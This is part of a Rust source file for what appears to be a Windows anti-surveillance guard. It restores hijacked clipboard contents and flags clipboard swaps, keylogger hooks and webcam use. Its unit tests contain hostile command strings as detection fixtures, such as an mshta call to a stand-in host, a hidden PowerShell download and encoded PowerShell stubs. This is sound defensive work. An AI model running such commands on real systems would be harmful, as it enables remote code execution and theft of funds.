        let wide: Vec<u16> = text.encode_utf16().chain(std::iter::once(0)).collect();
        let byte_len = wide.len() * 2;
        unsafe {
            let mut opened = false;
            for _ in 0..3 {
                if OpenClipboard(hwnd) != 0 {
                    opened = true;
                    break;
                }
                std::thread::sleep(Duration::from_millis(10));
            }
            if !opened {
                return false;
            }
            let hmem = GlobalAlloc(GMEM_MOVEABLE, byte_len);
            if hmem.is_null() {
                CloseClipboard();
                return false;
            }
            let dst = GlobalLock(hmem) as *mut u16;
            if dst.is_null() {
                let _ = windows_sys::Win32::Foundation::GlobalFree(hmem);
                CloseClipboard();
                return false;
            }
            std::ptr::copy_nonoverlapping(wide.as_ptr(), dst, wide.len());
            GlobalUnlock(hmem);
            EmptyClipboard();
            let set_ok = !SetClipboardData(CF_UNICODETEXT, hmem).is_null();
            if !set_ok {
                let _ = windows_sys::Win32::Foundation::GlobalFree(hmem);
            }
            CloseClipboard();
            set_ok
        }
    }

    fn handle_live_clipboard_update(hwnd: HWND, guard: &Arc<SurveillanceGuard>) {
        let seq = unsafe { GetClipboardSequenceNumber() };
        let Some(text) = read_clipboard_text(hwnd) else {
            return;
        };
        let mut owner_pid = 0u32;
        let owner_hwnd = unsafe { GetClipboardOwner() };
        if !owner_hwnd.is_null() {
            unsafe {
                GetWindowThreadProcessId(owner_hwnd, &mut owner_pid);
            }
        }
        let mut fg_pid = 0u32;
        let fg_hwnd = unsafe { GetForegroundWindow() };
        if !fg_hwnd.is_null() {
            unsafe {
                GetWindowThreadProcessId(fg_hwnd, &mut fg_pid);
            }
        }

        let owner_exe = crate::engine::process_integrity::query_process_image_path(owner_pid)
            .unwrap_or_default();
        let owner_process = crate::engine::process_integrity::extract_basename_lower(&owner_exe);
        let fg_exe = crate::engine::process_integrity::query_process_image_path(fg_pid)
            .unwrap_or_default();
        let fg_process = crate::engine::process_integrity::extract_basename_lower(&fg_exe);

        let gate_opt = guard
            .integrity_gate
            .read()
            .ok()
            .and_then(|g| g.clone());
        let outcome = guard.evaluate_clipboard_change(
            ClipboardChangeInput {
                seq,
                text,
                owner_pid,
                owner_process,
                owner_exe,
                foreground_pid: fg_pid,
                foreground_process: fg_process,
                now: Instant::now(),
            },
            gate_opt.as_deref(),
            true,
        );
        if let Some(orig) = outcome.rollback_to {
            if write_clipboard_text(hwnd, &orig) {
                let new_seq = unsafe { GetClipboardSequenceNumber() };
                guard.record_self_rollback_seq(new_seq);
            }
        }
    }

    pub fn run_clipboard_message_loop(guard: Arc<SurveillanceGuard>) {
        unsafe {
            let class_name: Vec<u16> = "TraceboxClipGuardWnd\0".encode_utf16().collect();
            let hinst = GetModuleHandleW(std::ptr::null());
            let wc = WNDCLASSEXW {
                cbSize: size_of::<WNDCLASSEXW>() as u32,
                style: 0,
                lpfnWndProc: Some(clip_wnd_proc),
                cbClsExtra: 0,
                cbWndExtra: 0,
                hInstance: hinst,
                hIcon: std::ptr::null_mut(),
                hCursor: std::ptr::null_mut(),
                hbrBackground: std::ptr::null_mut(),
                lpszMenuName: std::ptr::null(),
                lpszClassName: class_name.as_ptr(),
                hIconSm: std::ptr::null_mut(),
            };
            let atom = RegisterClassExW(&wc);
            if atom == 0 && GetLastError() != 1410 {
                return;
            }
            let title: Vec<u16> = "TraceboxClipGuard\0".encode_utf16().collect();
            let hwnd = CreateWindowExW(
                0,
                class_name.as_ptr(),
                title.as_ptr(),
                0,
                0,
                0,
                0,
                0,
                HWND_MESSAGE,
                std::ptr::null_mut(),
                hinst,
                std::ptr::null(),
            );
            if hwnd.is_null() {
                return;
            }
            let ctx = Box::new(ClipWndCtx {
                guard: Arc::clone(&guard),
            });
            let ctx_ptr = Box::into_raw(ctx);
            windows_sys::Win32::UI::WindowsAndMessaging::SetWindowLongPtrW(
                hwnd,
                -21,
                ctx_ptr as isize,
            );
            guard
                .clipboard_hwnd
                .store(hwnd as isize, Ordering::Release);

            if AddClipboardFormatListener(hwnd) != 0 {
                guard
                    .clipboard_listener_active
                    .store(true, Ordering::Release);
                let mut msg: MSG = zeroed();
                while !guard.stop_flag.load(Ordering::Acquire)
                    && GetMessageW(&mut msg, std::ptr::null_mut(), 0, 0) > 0
                {
                    TranslateMessage(&msg);
                    DispatchMessageW(&msg);
                }
                RemoveClipboardFormatListener(hwnd);
            }
            guard
                .clipboard_listener_active
                .store(false, Ordering::Release);
            guard.clipboard_hwnd.store(0, Ordering::Release);
            DestroyWindow(hwnd);
            drop(Box::from_raw(ctx_ptr));
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn crypto_clipper_auto_rollback_reentrancy_and_protected_pid_guard_work() {
        let guard = SurveillanceGuard::new_isolated();
        let t0 = Instant::now();
        let legit_btc = "bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh";
        let evil_btc = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa";

        // 1. User copies legitimate BTC address
        let o1 = guard.evaluate_clipboard_change(
            ClipboardChangeInput {
                seq: 100,
                text: legit_btc.to_string(),
                owner_pid: 4100,
                owner_process: "chrome.exe".to_string(),
                owner_exe: r"C:\Program Files\Google\Chrome\Application\chrome.exe".to_string(),
                foreground_pid: 4100,
                foreground_process: "chrome.exe".to_string(),
                now: t0,
            },
            None,
            false,
        );
        assert!(o1.rollback_to.is_none());

        // 2. Clipper swaps clipboard 120ms later from unsigned background PID 7777
        let o2 = guard.evaluate_clipboard_change(
            ClipboardChangeInput {
                seq: 101,
                text: evil_btc.to_string(),
                owner_pid: 7777,
                owner_process: "clipper_sim.exe".to_string(),
                owner_exe: r"C:\Temp\clipper_sim.exe".to_string(),
                foreground_pid: 4100,
                foreground_process: "chrome.exe".to_string(),
                now: t0 + Duration::from_millis(120),
            },
            None,
            false,
        );
        assert_eq!(o2.rollback_to.as_deref(), Some(legit_btc));
        assert_eq!(o2.should_suspend_pid, Some(7777));
        assert!(o2.clipper_event.unwrap().rollback_ms < 1500.0);

        // 3. Re-entrancy guard: self-rollback write within 500ms must NOT re-trigger
        guard.record_self_rollback_seq(102);
        let o3 = guard.evaluate_clipboard_change(
            ClipboardChangeInput {
                seq: 102,
                text: legit_btc.to_string(),
                owner_pid: std::process::id(),
                owner_process: "tracebox.exe".to_string(),
                owner_exe: String::new(),
                foreground_pid: 4100,
                foreground_process: "chrome.exe".to_string(),
                now: t0 + Duration::from_millis(130),
            },
            None,
            false,
        );
        assert!(o3.rollback_to.is_none());

        // 4. Protected PID (explorer.exe) must NEVER be marked for suspension
        let o4 = guard.evaluate_clipboard_change(
            ClipboardChangeInput {
                seq: 103,
                text: evil_btc.to_string(),
                owner_pid: 5555,
                owner_process: "explorer.exe".to_string(),
                owner_exe: r"C:\Windows\explorer.exe".to_string(),
                foreground_pid: 4100,
                foreground_process: "chrome.exe".to_string(),
                now: t0 + Duration::from_millis(200),
            },
            None,
            false,
        );
        assert_eq!(o4.should_suspend_pid, None, "explorer.exe must never be suspended");
    }

    #[test]
    fn clickfix_win32k_keylogger_and_consent_store_work_isolated() {
        let guard = SurveillanceGuard::new_isolated();
        let o_cf = guard.evaluate_clipboard_change(
            ClipboardChangeInput {
                seq: 1,
                text: "mshta https://verify.example.invalid/check.hta # CAPTCHA verification".to_string(),
                owner_pid: 2000,
                owner_process: "chrome.exe".to_string(),
                owner_exe: String::new(),
                foreground_pid: 2000,
                foreground_process: "chrome.exe".to_string(),
                now: Instant::now(),
            },
            None,
            false,
        );
        assert!(o_cf.clickfix_event.is_some());
        assert!(guard.is_clickfix_armed());

        // Win32k SetWindowsHookEx from unsigned non-browser PID -> alert
        assert!(guard
            .on_win32k_etw_event(9001, "evil_hook.exe", "", 1002, "SetWindowsHookEx", 0, None)
            .is_some());

        // GetAsyncKeyState rate threshold: 25 calls from background PID -> alert
        for i in 0..25 {
            let res = guard.on_win32k_etw_event(
                9002,
                "poller.exe",
                "",
                1003,
                "GetAsyncKeyState",
                0,
                None,
            );
            if i < 24 {
                assert!(res.is_none());
            } else {
                assert!(res.is_some());
            }
        }

        // ConsentStore NonPackaged `#` decoding and LastUsedTimeStop == 0 active check
        assert_eq!(
            decode_non_packaged_consent_app_id("C:#Program Files#App#cam.exe"),
            r"C:\Program Files\App\cam.exe"
        );
        let active = guard.evaluate_consent_snapshot(&[
            ConsentCaptureEntry {
                capability: "webcam".to_string(),
                hive: "HKCU".to_string(),
                app_id: "C:#Temp#spy.exe".to_string(),
                exe_path: r"C:\Temp\spy.exe".to_string(),
                non_packaged: true,
                active_now: true,
                last_used_start_filetime: 133_000_000_000,
                last_used_stop_filetime: 0,
            },
            ConsentCaptureEntry {
                capability: "microphone".to_string(),
                hive: "HKCU".to_string(),
                app_id: "closed_app".to_string(),
                exe_path: "closed_app".to_string(),
                non_packaged: false,
                active_now: false,
                last_used_start_filetime: 133_000_000_000,
                last_used_stop_filetime: 133_000_000_100,
            },
        ]);
        assert_eq!(active.len(), 1);
        assert_eq!(active[0].capability, "webcam");
    }

    #[test]
    fn crypto_clipper_sla_is_strictly_under_1500ms_and_window_filters_events() {
        let guard = SurveillanceGuard::new_isolated();
        let t0 = Instant::now();
        let legit_btc = "bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh";
        let evil_btc = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa";

        // Seed legitimate copy at t0
        let _ = guard.evaluate_clipboard_change(
            ClipboardChangeInput {
                seq: 1,
                text: legit_btc.to_string(),
                owner_pid: 4100,
                owner_process: "chrome.exe".to_string(),
                owner_exe: String::new(),
                foreground_pid: 4100,
                foreground_process: "chrome.exe".to_string(),
                now: t0,
            },
            None,
            false,
        );

        // At exactly 1500 ms -> strict `< 1500 ms` must NOT fire rollback
        let at_1500 = guard.evaluate_clipboard_change(
            ClipboardChangeInput {
                seq: 2,
                text: evil_btc.to_string(),
                owner_pid: 7777,
                owner_process: "clipper_sim.exe".to_string(),
                owner_exe: String::new(),
                foreground_pid: 4100,
                foreground_process: "chrome.exe".to_string(),
                now: t0 + Duration::from_millis(CLIPPER_ROLLBACK_SLA_MS),
            },
            None,
            false,
        );
        assert!(
            at_1500.rollback_to.is_none(),
            "rollback at exactly 1500 ms must not fire under strict < 1500 ms SLA"
        );

        // At 1499 ms after prev_seen_at (t0 + 1500 + 1499) -> MUST fire rollback
        let at_1499 = guard.evaluate_clipboard_change(
            ClipboardChangeInput {
                seq: 3,
                text: legit_btc.to_string(),
                owner_pid: 7778,
                owner_process: "clipper_sim2.exe".to_string(),
                owner_exe: String::new(),
                foreground_pid: 4100,
                foreground_process: "chrome.exe".to_string(),
                now: t0 + Duration::from_millis(CLIPPER_ROLLBACK_SLA_MS + 1499),
            },
            None,
            false,
        );
        assert_eq!(at_1499.rollback_to.as_deref(), Some(evil_btc));

        // window_secs filtering
        let st_all = guard.status(None, None, Some(60));
        assert_eq!(st_all.rollback_events.len(), 1);
    }

    #[test]
    fn surveillance_status_sanitizes_user_paths_sids_and_local_ip_in_synthetic_records() {
        let guard = SurveillanceGuard::new_isolated();
        let test_sid = "S-1-5-21-100001-200002-300003-1001";
        let local_ip = crate::engine::process::detect_primary_local_ipv4()
            .map(|ip| ip.to_string())
            .unwrap_or_else(|| "10.0.0.10".to_string());

        guard.evaluate_consent_snapshot(&[ConsentCaptureEntry {
            capability: "webcam".to_string(),
            hive: "HKCU".to_string(),
            app_id: format!(r"C:\Users\Alice\sample_tool.exe {test_sid} {local_ip}"),
            exe_path: format!(r"C:\Users\Alice\AppData\sample_helper.exe --peer={local_ip}"),
            non_packaged: true,
            active_now: true,
            last_used_start_filetime: 133_000_000_000,
            last_used_stop_filetime: 0,
        }]);

        let t0 = Instant::now();
        let legit_btc = "bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh";
        let evil_btc = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa";
        let _ = guard.evaluate_clipboard_change(
            ClipboardChangeInput {
                seq: 1,
                text: legit_btc.to_string(),
                owner_pid: 4100,
                owner_process: "chrome.exe".to_string(),
                owner_exe: String::new(),
                foreground_pid: 4100,
                foreground_process: "chrome.exe".to_string(),
                now: t0,
            },
            None,
            false,
        );
        let _ = guard.evaluate_clipboard_change(
            ClipboardChangeInput {
                seq: 2,
                text: evil_btc.to_string(),
                owner_pid: 7777,
                owner_process: format!("sample_tool.exe ({test_sid})"),
                owner_exe: r"C:\Users\Alice\sample_tool.exe".to_string(),
                foreground_pid: 4100,
                foreground_process: "chrome.exe".to_string(),
                now: t0 + Duration::from_millis(50),
            },
            None,
            false,
        );
        let _ = guard.evaluate_clipboard_change(
            ClipboardChangeInput {
                seq: 3,
                text: format!(r"powershell -w hidden C:\Users\Alice\sample_helper.exe http://{local_ip}/p"),
                owner_pid: 7778,
                owner_process: "sample_helper.exe".to_string(),
                owner_exe: String::new(),
                foreground_pid: 7778,
                foreground_process: "sample_helper.exe".to_string(),
                now: t0 + Duration::from_millis(100),
            },
            None,
            false,
        );
        let _ = guard.on_win32k_etw_event(
            9005,
            &format!("sample_tool.exe {test_sid}"),
            "",
            1002,
            "SetWindowsHookEx",
            0,
            None,
        );

        let st = guard.status(None, None, None);
        let serialized = serde_json::to_string(&st).expect("serialize surveillance status");
        assert!(!serialized.contains("Alice"));
        assert!(!serialized.contains(test_sid));
        if local_ip != "10.0.0.10" {
            assert!(!serialized.contains(&local_ip));
        }
        assert!(serialized.contains("%USERPROFILE%"));
        assert!(serialized.contains("S-1-5-21-REDACTED"));
    }

    #[test]
    fn t5_preview_redacted_multibyte_utf8_no_panic() {
        let emoji_prefix = "\u{1F44D}\u{1F44D} powershell -enc AAAAAAAAAAAAAAAA";
        let out1 = preview_redacted(emoji_prefix);
        assert!(out1.contains("...AAAA"));
        assert!(out1.starts_with("\u{1F44D}\u{1F44D} "));

        let cjk_both = "你好世界测试命令 powershell -enc 中文测试结尾";
        let out2 = preview_redacted(cjk_both);
        assert_eq!(out2, "你好世界测试...测试结尾");

        let short_emoji = "👍👍👍";
        assert_eq!(preview_redacted(short_emoji), short_emoji);
    }

    #[test]
    fn t5_ring_queues_evict_oldest_keep_newest() {
        let guard = SurveillanceGuard::new_isolated();
        let t0 = Instant::now();
        let legit_btc = "bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh";
        let evil_btc = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa";

        for i in 0..150usize {
            let proc_name = format!("proc_{i:03}.exe");
            let _ = guard.evaluate_clipboard_change(
                ClipboardChangeInput {
                    seq: (i as u32) * 3 + 1,
                    text: "powershell -enc SQBFAFgA".to_string(),
                    owner_pid: 2000 + i as u32,
                    owner_process: proc_name.clone(),
                    owner_exe: String::new(),
                    foreground_pid: 2000 + i as u32,
                    foreground_process: proc_name.clone(),
                    now: t0,
                },
                None,
                false,
            );

            // Reset clipper baseline with legit BTC, then hijack with evil BTC
            let _ = guard.evaluate_clipboard_change(
                ClipboardChangeInput {
                    seq: (i as u32) * 3 + 2,
                    text: legit_btc.to_string(),
                    owner_pid: 1000,
                    owner_process: "chrome.exe".to_string(),
                    owner_exe: String::new(),
                    foreground_pid: 1000,
                    foreground_process: "chrome.exe".to_string(),
                    now: t0,
                },
                None,
                false,
            );
            let _ = guard.evaluate_clipboard_change(
                ClipboardChangeInput {
                    seq: (i as u32) * 3 + 3,
                    text: evil_btc.to_string(),
                    owner_pid: 3000 + i as u32,
                    owner_process: proc_name.clone(),
                    owner_exe: String::new(),
                    foreground_pid: 1000,
                    foreground_process: "chrome.exe".to_string(),
                    now: t0 + Duration::from_millis(50),
                },
                None,
                false,
            );

            let _ = guard.on_win32k_etw_event(
                4000 + i as u32,
                &proc_name,
                "",
                1002,
                "SetWindowsHookEx",
                0,
                None,
            );
        }

        let st = guard.status(Some(200), None, None);
        assert_eq!(st.clickfix_events.len(), MAX_EVENTS_KEPT);
        assert_eq!(st.clickfix_events[0].foreground_process, "proc_149.exe");
        assert!(!st.clickfix_events.iter().any(|e| e.foreground_process == "proc_000.exe"));

        assert_eq!(st.rollback_events.len(), MAX_EVENTS_KEPT);
        assert_eq!(st.rollback_events[0].attacker_process, "proc_149.exe");
        assert!(!st.rollback_events.iter().any(|e| e.attacker_process == "proc_000.exe"));

        assert_eq!(st.keylogger_events.len(), MAX_EVENTS_KEPT);
        assert_eq!(st.keylogger_events[0].process_name, "proc_149.exe");
        assert!(!st.keylogger_events.iter().any(|e| e.process_name == "proc_000.exe"));
    }
}
